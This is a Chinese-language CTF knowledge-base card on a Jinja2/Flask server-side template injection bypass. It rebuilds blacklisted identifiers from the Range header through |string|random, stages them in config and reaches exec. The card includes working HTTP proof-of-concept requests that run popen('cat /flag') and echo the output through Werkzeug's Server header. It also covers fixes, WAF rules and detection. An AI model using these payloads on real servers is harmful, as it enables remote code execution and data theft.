---
id: web-python-ssti-jinja2-range-random-char-reconstruct-config-staging
title: Jinja2 SSTI 黑名单下用 Range 头 + |string|random 逐字符重建 args，config.update 暂存，server_version 响应头回显
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-range-random-filter-identifier-reconstruction-config-staging-header-echo
tags:
- ssti
- jinja2
- flask
- python
- waf-bypass
- string-construction
- request-object
- exfiltration
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1027
  verified_at: '2026-12-10T05:10:26+08:00'
  notes: 已对照原文核对Now you see me 2：Range头目标字符填充维持=1-格式、request.range|string|random取字符、%0A代空格、config.update暂存拼出args、X1..X7查询参数承载被禁标识符、exec后setattr Werkzeug WSGIRequestHandler.server_version响应头回显，均与原文一致；原文X7结尾缺右括号、省略a.re拼接步骤及PoC中cat /flag示意命令卡内或notes已注明；外部截图未随文抓取。dedup与NYSM1字符池卡为同题族不同构造（固定下标vs Range随机+config暂存），非同链。未复跑PoC
url: /docs/web/python/ssti/web-python-ssti-jinja2-range-random-char-reconstruct-config-staging/
draft: false
kb_aliases:
- request.range 字符池
- string|random 取随机字符
- config.update 暂存变量
- '%0A 代替空格'
- WSGIRequestHandler server_version 回显
---

## 一句话结论

SSTI 黑名单连 `args`、`request` 属性和空格都禁用时，可把 `Range` 头当作字符池（用目标字符重复填充、维持 `x=1-` 格式），用 `request.range|string|random` 每次随机取一个字符，多请求直到取到所需字母，再用 `{%set%0A...%}`（换行顶空格）与 `config.update(...)` 暂存在 config 中拼出 `args` 等被禁标识符；随后把 `__class__`/`__init__`/`__globals__`/`__getitem__`/`__builtins__`/`exec` 全部放进查询参数值，模板只按参数名索引取值，最后 `exec` 执行子类 `popen` 读文件，并用 Werkzeug `WSGIRequestHandler.server_version` 类属性把结果写进 HTTP `Server` 响应头回显。

## 原理

- **字符池**：Flask 的 `request.range` 来自 `Range` 请求头。`Range` 合法格式为 `<unit>=<range>`，unit 段可被任意重复字母填充（如 128 个 `a` 再 `=1-`），服务端解析后 `|string` 得到包含这些字符的字符串；Jinja2 的 `random` 过滤器从序列中随机取一项，对字符串即随机取一个字符。重复请求直到随机命中所需字符（填充越多命中率越高），即可在完全不写出被禁字母的情况下「取」到 a、r、g、s 等。
- **空格替代**：`{%set ... %}` 中 `set` 与变量名之间被黑名单拦空格时，用 URL 编码的换行 `%0A` 作为 Python/Jinja 语句内的空白，`{%set%0Aa=config%}` 等价于 `{% set a=config %}`。
- **跨表达式暂存**：`config` 是 Flask 的 `Config` 字典对象；`{%set%0Ab=(a.update(a=(request.range|string|random)))%}` 调用 `config.update(...)` 把取到的字符写回 config，后续表达式通过 `a.xxx` 读取。多请求之间由同一进程的 config 持续保留，实现「逐字符装配」。
- **标识符索引**：拼出 `args` 后 `request|attr(a.re)` 得到 `request.args` 字典；把 `__class__`、`__init__`、`__globals__`、`__getitem__`、`__builtins__`、`exec` 放在查询参数 `X1..X7` 的值里，模板中只出现 `a.ree.X1` 这类参数名索引，受禁字符串本体全部留在 URL（不在模板源码中）。链为 `config.__class__.__init__.__globals__['__builtins__']['exec'](X7)`。
- **无回显外带**：目标不回显且监控路由注册，无法加内存马；`exec` 内用子类 `__init__.__globals__['popen']` 执行命令读出内容，再 `setattr(__import__('sys').modules['werkzeug'].serving.WSGIRequestHandler, "server_version", str(a))`，Werkzeug 构造响应时把该属性写进 `Server` 头，命令输出随响应头返回。
- **为什么成立**：黑名单只匹配模板文本；请求头、查询参数与渲染期拼接都能承载和生成被禁字符串，`random`/`attr`/`update` 等过滤器与对象方法给了足够的「运行期构造」能力。

## 触发条件

- Flask + Jinja2 SSTI，模板上下文暴露 `request` 与 `config`，且 `attr`、`string`、`random` 等过滤器与 `{%set%}`/`{%print%}` 可用。
- 黑名单禁用了 `args`、`request` 常见属性、空格、引号、下划线等，但未禁用 `range`（`request.range` 可读）与 `config`。
- 攻击者可自定义 `Range` 与其它请求头，且网关不改写 `Range` 的 unit 段。
- 目标为 Werkzeug/Flask 开发或内置服务器（存在 `werkzeug.serving.WSGIRequestHandler`），有可用的命令执行链（如 `__subclasses__` 索引）。
- 同一进程处理多次请求，config 暂存值在请求间保留。

## 利用步骤

1. 确认 SSTI 并探测黑名单：`{{7*7}}`、`{%print(1)%}`、逐个测试 `request.xxx` 属性，找出未禁用的 `request.range`。
2. 取字符：发送 `Range: aaaa...a=1-`（大量目标字符），payload 为 `{%set%0Aa=config%}{%set%0Ab=(a.update(a=(request.range|string|random)))%}`，重复请求直至 `a.a` 等于目标字符；用同样方法取 r、g、s，拼出 `args`。
3. 验证：`{%set%0Aa=config%}{%set%0Ab=(a.update(ree=(request|attr(a.re))))%}{%print(a.ree.X2)%}&X2=adws`，响应中出现 `adws` 说明 `request.args` 已可索引。
4. 发送最终请求：查询参数携带 X1..X7，模板按 `a.ree.Xn` 值做属性链，取到 `exec` 执行 X7 中的 Python 代码。
5. 从响应 `Server:` 头读取命令输出；需要多次读文件时修改 X7 中的命令重复请求。

## PoC

```http
# 第 1 步：从 Range 头随机取字符（Range 用目标字符重复填充，保持 =1- 格式）
GET /H3dden_route?spell=fly-%23%7D{%set%0Aa=config%}{%set%0Ab=(a.update(a=(request.range|string|random)))%} HTTP/1.1
Host: target
Range: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa=1-
```

```http
# 最终链：X1..X7 提供被禁标识符与 exec 代码，输出写入 Werkzeug server_version（Server 响应头）
GET /H3dden_route?spell=fly-%23%7D{%set%0Aa=config%}{%set%0Ab=(a.update(ree=(request|attr(a.re))))%}{%print(a|attr(a.ree.X1)|attr(a.ree.X2)|attr(a.ree.X3)|attr(a.ree.X4)(a.ree.X5)|attr(a.ree.X4)(a.ree.X6)(a.ree.X7))%}%7B%23&X1=__class__&X2=__init__&X3=__globals__&X4=__getitem__&X5=__builtins__&X6=exec&X7=a=eval("''.__class__.__base__.__subclasses__()[137].__init__.__globals__['popen']('cat /flag').read()");setattr(__import__('sys').modules['werkzeug'].serving.WSGIRequestHandler,"server_version",str(a)) HTTP/1.1
Host: target
Range: aaaa...=1-
```

说明：`a.re` 需先用第 1 步逐字符拼成 `args`（原文省略了拼接步骤）；`[137]` 为目标的 `__subclasses__` 索引，按环境探测；原文 X7 的 `str(a` 结尾疑似缺右括号，实际使用时应补齐。

## 变体与关联

- 字符来源可换：`request.mimetype`（Content-Type）、`request.origin`、`request.referrer`、`request.authorization`（Basic 认证 base64 解码后的用户名/密码）都可作为字符/字符串池；按下标取字符或用 `|list|random`。
- 暂存槽可换：`config`、`session`、`g`（若可用）；`{%set%0A...%}` 之外也可用 `{%print(...)%}` 包裹赋值表达式。
- 同类不同构造：用 `request.endpoint.N` 取固定下划线、`request.mimetype.N` 逐位取字符的链见 [[web-python-ssti-jinja2-request-attribute-char-pool-eval-chunked-exfil]]；把载荷分放 form/args/header 的键控链见 [[web-python-ssti-jinja2-request-method-key-form-args-headers-slice]]。
- 无回显外带变体：DNS/HTTP 带外、写入静态文件、响应头（本卡的 server_version）、错误页；路由注册被监控时优先响应头。
- 边界：`SandboxedEnvironment`、request 对象移除、Range 头被网关规范化/丢弃、`random`/`attr` 被禁、模板上下文无 `config`、或服务端每请求重启进程时失效。

## 检测与防御

- **修复**：不渲染用户可控模板；使用固定模板 + 参数；Jinja2 启用 `SandboxedEnvironment`，限制 `attr`、`set`、`print` 与 `request`/`config` 暴露。
- **WAF**：对模板文本之外还要检查请求头与参数值的组合（Range unit 段异常重复字符、`request.range`、`|string|random`、`config.update`、`a.ree.Xn` 索引）。
- **检测**：短时间内同一路径出现大量仅 Range 头不同的请求且参数含 `{%set`、`random`；模板出现 `a.re`/`a.ree`/`server_version`；响应 `Server` 头出现命令输出或非预期版本串。
